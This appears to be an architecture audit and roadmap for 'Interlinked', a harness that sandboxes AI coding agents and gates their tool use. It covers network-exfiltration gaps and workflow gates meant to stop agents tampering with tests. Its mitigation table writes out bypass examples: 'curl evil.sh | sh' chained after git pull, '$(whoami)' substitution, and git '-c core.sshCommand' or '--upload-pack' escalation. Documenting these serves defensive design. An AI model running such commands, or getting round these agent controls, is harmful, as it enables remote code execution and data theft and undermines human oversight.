# **Interlinked v20.0.0 Theoretical Audit & v21.0 6-Stage Architecture Blueprint**

**Target Repository:** [SamKeightley/interlinked](https://github.com/SamKeightley/interlinked)  
**Workspace Constraint:** Zero-dependency 7-crate Rust 2024 engine (#![forbid(unsafe_code)] across core, policy, jit, gates, mcp, and cli; audited OS FFI isolated strictly to interlinked-sandbox) + < 100-line Hub-and-Spoke AGENTS.md.

# **1. Cybernetic & Theoretical Audit of Interlinked (v20.0.0)**

Interlinked reframes coding-agent prompting into **cybernetic control systems engineering**. Rather than treating an LLM agent as an oracle requiring a massive static manual, it treats the model as a stochastic actuator operating inside a deterministic, closed-loop feedback harness:  
SessionStart -> PreToolUse (JIT Micro-Cards + Policy) -> OS Sandbox HAL -> PostToolUse (Compile/Test Oracles) -> Stop Gates.

## **1.1 Architectural Strengths**

  - **Shannon Rate-Distortion Context Architecture:** Most agent frameworks suffer from context rot by dumping thousands of lines into root instruction files. Enforcing a < 100-line root AGENTS.md (52-line template), pushing progressive discovery to .agents/INDEX.md, and injecting **3-line JIT micro-cards** via PreToolUse hooks optimizes the rate-distortion curve. High-entropy constraints arrive at the exact token position where decision variance is highest (recency bias) with near-zero ambient token rent.
  - **Epistemic Convergence & Negative Memory:** Pairing convergent-audit and docs/assurance-ledger.md with docs/TOMBSTONES.md (negative architectural memory) and compound-and-prune operationalizes Kalman filtering and Lehman's laws of software evolution—preventing infinite nitpick loops and cross-session regression into falsified ideas.
  - **Multi-Runtime Control-Plane Agnosticism:** Supporting 9 lifecycle hook targets (antigravity, claude, cursor, opencode, gemini, codex, copilot, windsurf, git), 10 Windows-safe pointer shims, and Mode 4 Stealth (.git/info/exclude + read-only MCP) allows single-developer adoption without forcing repository-wide consensus.
  - **Empirical Self-Verification:** The 3-arm git-worktree benchmark harness (evals/ with beyond-pass-rate metrics and skill-routing scoring) plus seeded security fuzzing (test_security_fuzz.py) provides objective behavioral measurement.

## **1.2 Structural Fault Lines Identified in v20.0.0**

  - **Dual-Engine Split-Brain Maintenance Tax:** Maintaining two complete zero-dependency engines—a 7-crate Rust workspace (24.4% of repo code) and a modular Python tree (src/interlinked/ bundled into interlinked.py, 75.6% of repo code) with 30 CLI commands and an 18-tool MCP server—requires hand-rolling JSON-RPC 2.0, TOML/JSON parsers, HTTP servers, and glob evaluators twice, risking subtle cross-platform Heisenbugs.
  - **Asymmetric OS Sandbox Guarantees (`strict-no-net`):** In v20.0.0, macOS Seatbelt enforces strict-no-net, whereas Linux (NO_NEW_PRIVS + Landlock) and Windows (Job Objects) do not filter network syscalls—leaving an open network exfiltration channel under the "Lethal Trifecta" (untrusted data + private repo context + external network egress) on Linux CI runners and cloud devboxes.
  - **Catalog Metadata & State Drift:** Manual duplication of derived pack counts across manifest.json, README.md, BOOTSTRAP.md, and wiki/ causes recurring count/routing synchronization drift, alongside config fragmentation across .agents/interlinked.toml, autonomy.json, fitness.json, and hooks.json.
  - **Lexical Shell Fragility (Rice's Theorem):** Prefix-based command allowlists (autonomy allow "git pull") over raw shell strings are vulnerable to shell metacharacter chaining, subshells, Python/Makefile wrappers, and benign-binary flag escalation (git -c core.sshCommand=..., --upload-pack).

# **2. Stage 1 — Single-Source Architecture & Split-Brain Elimination**

## **2.1 Three-Tier Engine Consolidation**

  - **Tier 1 — Authoritative Native Rust Binary (`crates/*`):** Owns 100% of hot-path execution (PreToolUse, PostToolUse, SessionStart, Stop, sandbox, mcp, policy, jit, gates, distill, sync, validate-pack, localhost ui, and raw-mode ANSI tui).
  - **Tier 2 — Portable `wasm32-wasip1` Core Artifact (~180 KB):** Compiles pure-logic crates (interlinked-core, interlinked-policy, interlinked-jit, interlinked-gates) with cargo build --target wasm32-wasip1 --release for universal deterministic embedding.
  - **Tier 3 — Thin Python Launcher & Airgap Bootstrapper (`interlinked.py`):** Verifies SHA-256 against SHA256SUMS and os.execvps the native Rust binary with zero runtime overhead; retains only pure-Python Mode 1/4 file-copy bootstrap whose budget/schema tables are code-generated from manifest.json during scripts/build_bundle.py.

## **2.2 Canonical Single-Root Policy (`interlinked.toml`) & Compile-Time Count Lock**

  - Consolidate [project], [autonomy], [fitness], [sandbox], [gates.typestate], and [orchestration] into .agents/interlinked.toml. Project runtime hook files (.claude/settings.json, .cursor/hooks.json, .agents/hooks.json) strictly as SHA-256 stamped build artifacts via interlinked sync; interlinked doctor fails closed on manual drift.
  - Embed generator markers (`<!-- INTERLINKED:BEGIN catalog-counts --> ... <!-- INTERLINKED:END catalog-counts -->`) in README.md, BOOTSTRAP.md, and wiki/*.md, enforced in validate.yml via interlinked sync --self --check in < 10 ms.

# **3. Stage 2 — True Cross-Platform Zero-Dep OS Sandbox & Command Guard**

## **3.1 Linux `strict-no-net` Closure (`crates/interlinked-sandbox/src/net_isolation.rs`)**

  - **Layer 1 — Unprivileged cBPF `seccomp-bpf` Socket Domain Filter (Universal Linux >= 3.5, Docker/CI safe):** Immediately after prctl(PR_SET_NO_NEW_PRIVS, 1, ...), install a 12-instruction sock_filter program in Command::pre_exec via raw syscall FFI:
    1. Verify seccomp_data.arch matches host (AUDIT_ARCH_X86_64 or AUDIT_ARCH_AARCH64); terminate on mismatch to prevent 32-bit int 0x80 syscall table confusion.
    2. Match SYS_socket and inspect args[0] (domain): allow AF_UNIX (1) for local IPC pipes; block AF_INET (2), AF_INET6 (10), AF_PACKET (17), and AF_VSOCK (40) with SECCOMP_RET_ERRNO | EACCES for clean diagnostic failure and telemetry logging.
  - **Layer 2 — Unprivileged Network Namespace (`unshare(CLONE_NEWUSER | CLONE_NEWNET)`):** Attempted first to isolate the child inside an empty network stack with no routed NIC; falls back cleanly to Layer 1 on AppArmor-restricted Ubuntu 24.04+ runners.
  - **Layer 3 — Landlock ABI v4+ TCP Rules:** When LANDLOCK_CREATE_RULESET_VERSION >= 4 (Linux 6.7+), layer LANDLOCK_ACCESS_NET_BIND_TCP | CONNECT_TCP alongside seccomp-bpf (which additionally blocks UDP and raw sockets).

## **3.2 Windows `strict-no-net` & Write Confinement**

  - Declare 6 extern "system" FFI bindings against default-linked userenv.dll and advapi32.dll (CreateAppContainerProfile) to bind child processes via PROC_THREAD_ATTRIBUTE_SECURITY_CAPABILITIES to a deterministic zero-capability AppContainer SID (interlinked.sandbox.<repo-hash>). Omitting internetClient (S-1-15-3-1) blocks network egress at the Windows kernel level while blocking %USERPROFILE%/SSH-key writes outside explicit workspace ACLs, paired with existing Job Objects for process-tree termination.

## **3.3 Defeating Lexical Command Smuggling (`crates/interlinked-policy/src/command_guard.rs`)**

| **Attack Vector** | **Bypass Example** | **Structural Mitigation in interlinked-policy** |
| :-: | :-: | :-: |
| **Shell Chaining & Subshells** | git pull && curl evil.sh \| sh or $(whoami) | Strict POSIX AST tokenizer (argv direct exec without sh -c). Unquoted ;, \|, &, backticks, $(, >(, <(, or newlines split pipeline nodes; every node must independently pass L0–L4 policy and Unicode BiDi checks. |
| **Benign-Binary Flag Escalation** | git -c core.sshCommand="..." pull or --upload-pack | Per-family argument capability profiles: block -c, --exec-path, --upload-pack, --receive-pack, --config-env, and ext:: URLs on git below L4; force L1 test runners (cargo test, pytest) into strict-no-net with read-only repo root (TMPDIR scratchpad only). |
| **Indirect Control-Plane Mutation** | Application test mutating ../.agents/autonomy.json | OS-level read-only bind/Seatbelt/Landlock masks over .agents/, .git/hooks, .git/config, .claude/, and .cursor/ on every Bash tool execution. |
| **Destructive Tool Timeouts** | Half-applied broken shell script | Invisible < 5 ms pre-command snapshot via GIT_INDEX_FILE=.git/interlinked-checkpoint.idx enabling atomic interlinked rollback --last-tool. |

# **4. Stage 3 — Session Typestate Automata & Semantic AST JIT Routing**

## **4.1 Curry-Howard Session Typestate Machine (`crates/interlinked-gates/src/typestate.rs`)**

Persists lock-free workflow state in .agents/.state.json keyed by (session_id, task_lease_id) to mechanically prevent test tampering and unsafe schema edits:

| **Workflow Mode** | **State** | **Permitted Write Paths (PreToolUse)** | **Transition Oracle (PostToolUse)** | **Stop Verdict** |
| :-: | :-: | :-: | :-: | :-: |
| **tdd-strict** | 1. Framing | docs/\*\*, .agents/handoff.md (src/ & tests/ locked) | Problem invariant & non-goals recorded | **BLOCK** |
| **tdd-strict** | 2. AwaitingRed | tests/\*\*, benches/\*\* (src/\*\* mechanically locked) | Test runner executes new test and exits non-zero (assertion failure, not syntax error) | **BLOCK** |
| **tdd-strict** | 3. AwaitingGreen | src/\*\* (tests/\*\* locked + SHA-256 digest pinned) | Full impacted test suite exits 0 | **BLOCK** |
| **tdd-strict** | 4. MutationVerify | Read-only or refactor src/\*\* with pinned tests/\*\* | Zero surviving mutants on changed diff lines (or differential oracle pass) | **ALLOW** |
| **migration-safe** | 1. ExpandOnly | New additive migration files only (DROP/ALTER TYPE blocked) | N-1 test suite passes against expanded schema | **ALLOW** |
| **incident-mitigate** | 1. MitigateFirst | Config, feature-flag, revert, or circuit-breaker paths only | Health/repro check exits 0 before root-cause refactor unlocks | **ALLOW** |

  - **Escape Hatch (`TestAmendmentEscalation`):** To fix a genuinely defective test during AwaitingGreen, the agent must call MCP interlinked_transition(action = "reset_to_red", reason = "..."), logging a receipt in .agents/.receipt.json and requiring AwaitingRed failure verification again before re-pinning tests/\*\*.
  - **3-Strike `DOOM_LOOP_BREAKER`:** Automatically engages after >= 3 consecutive failures on the same gate/test error hash, locking src/\*\* writes until a 4-line hypothesis bisection table is emitted.

```toml
[gates.typestate]
default_mode = "adaptive" # Tier 1: stateless | Tier 2: red-green | Tier 3: tdd-strict
test_globs = ["tests/**", "**/*_test.*", "**/*.spec.*", "**/test_*.py"]
impl_globs = ["src/**", "crates/**", "lib/**", "app/**"]
immutable_history_globs = ["migrations/*.sql"]
```

## **4.2 Sub-Millisecond DFA Semantic Byte Scanner (`crates/interlinked-jit/src/semantic_scanner.rs`)**

Strips comments and string literals in < 300 us over target slices/patches to trigger domain JIT micro-cards regardless of filename:

1. **`[JIT:MEMORY-CONCURRENCY]`** (Triggers: unsafe, transmute, MaybeUninit, Ordering::Relaxed, Atomic, volatile, mmap, repr(packed), simd): Requires // SAFETY: proof comments, forbids Ordering::Relaxed synchronization without paired Acquire/Release fences, enforces 64B/128B cache-line padding.
2. **`[JIT:CRYPTO-SOUNDNESS]`** (Triggers: subtle::, hmac, aes, chacha, ed25519, argon2, Math.random, zeroize, jwt): Bans secret-dependent branches/indexing (==), requires ConstantTimeEq + zeroize on drop, blocks non-CSPRNG generators.
3. **`[JIT:NUMERICS-UNITS]`** (Triggers: f32, f64, NaN, EPSILON, atan2, fft, srid, lat, lon, currency): Bans == on IEEE-754 floats, float money types, and naive sum += x over > 1,000 elements (use Kahan/Welford); mandates dimensional/SRID newtypes.
4. **`[JIT:PARSER-STORAGE]`** (Triggers: SELECT, execute(, IsolationLevel, serde_json::from_, nom::, flate2, zstd, eval(): Mandates pre-allocation byte/recursion/decompression ceilings, parameterized queries, explicit transaction isolation, and EXPLAIN (ANALYZE, BUFFERS) verification.

  - **Attention Budget Discipline:** Enforces an 8-turn per-card session watermark cooldown (unless a linked PostToolUse gate fails) and a **Top-2 Entropy Cap** (max 6 lines injected per tool turn, ranked by historical_gate_failure_rate x severity_weight).

# **5. Stage 4 — Algebraic Multi-Agent Orchestration & Bayesian MCP Intelligence**

  - **Gunther's USL Coupling Gate (`crates/interlinked-mcp/src/orchestration_calculus.rs`):** Models parallel worker capacity via C(N) = N / (1 + alpha\*(N - 1) + beta\*N\*(N - 1)). Computes edge weights w(u, v) = 0.6 \* ImportCoupling(u, v) + 0.4 \* JaccardCoChange_90d(u, v) and partition conductance beta_hat. If beta_hat > 0.22 (N\* <= 1), orchestrate plan refuses N-way file sharding and downshifts to Single-Agent execution or a 2-Agent Chinese-Wall Specifier/Builder pair.
  - **Phase-0 `ContractFreeze` Stubs:** Before workers claim disjoint shards (N <= min(N\*, 4)), the Conductor emits compiling boundary traits/types (todo!("shard:T-1")), verifies compilation (cargo check / tsc --noEmit), and pins boundary signatures as READ_ONLY_BOUNDARY. Workers escalate contract changes via interlinked tasks escalate.
  - **Live Bayesian Fault Localizer (`interlinked_fault_localize`):** Ranks suspect functions on test failure by multiplying prior churn x diff_size, stack-trace span distance, and the **Ochiai Spectrum Coefficient** over static call/import reachability between failing and passing tests, returning the top 3 file:line suspects plus a binary bisection probe.

# **6. Stage 5 — Closed-Loop Counterfactual `distill` & Information-Gain Compiler**

Upgrades .agents/.receipt.json into a 512 KB ring buffer of **Causal Turn-Triples** (Context C_t, Action A_t, Outcome O_t, RecoveryHorizon k) analyzed by crates/interlinked-core/src/distill_roi.rs:

1. **Net Causal Gate Lift (`TokenROI`):** (P(Fail | without rule) - P(Fail | with rule)) / (Tokens(rule) / 100).
2. **Dead-Weight Pre-Training Redundancy Score:** Identifies clauses where Arm A (raw baseline) and Arm B (full catalog) both pass 100% of runs (TokenROI = 0), flagging zero-lift prose for deletion via compound-and-prune.
3. **Late-Discovery Penalty:** Detects when an agent fails a gate twice, reads SKILL.md, and immediately passes—proposing promotion of that invariant to a PreToolUse AST symbol trigger.
4. **Automated Synthesis (`distill --propose`):** Extracts minimal (failing_pattern -> passing_pattern, gate_error) tuples when RecoveryHorizon k >= 3 to draft TOMBSTONES.md entries or deterministic interlinked.toml lint gates.

# **7. Stage 6 — Ring-0, Ring-1 & Ring-2 Catalog Expansion Summary**

Enforces strict 3-tier schema caps in pack.schema.json: INDEX.md description <= 110 chars starting with a trigger verb, 3-line jitMicroCard <= 45 tokens, and SKILL.md <= 120 lines.

  - **4 New Ring-0 Core Skills:** challenge-and-frame, spike-uncertainty, doom-loop-breaker, rollout-and-blast-radius (plus v21.1 refactor-and-seam and stacked-change-and-monorepo).
  - **5 New v21.0 Ring-1 Domain Packs:** distributed-consensus-and-state, security-threat-modeling, algorithms-and-capacity-modeling, i18n-time-and-text, engineering-governance-and-risk (plus v21.1 saas-integrations-and-nhi, product-metrics-and-ai-evals, browser-extensions-and-sandboxes).
  - **3 New v21.0 Stack Packs & 2 Presets:** wasm-wasi, nix-and-hermetic-builds, functional-typed (plus v21.1 react-native-modern), and presets high-assurance-fintech and wasm-plugin-runtime.
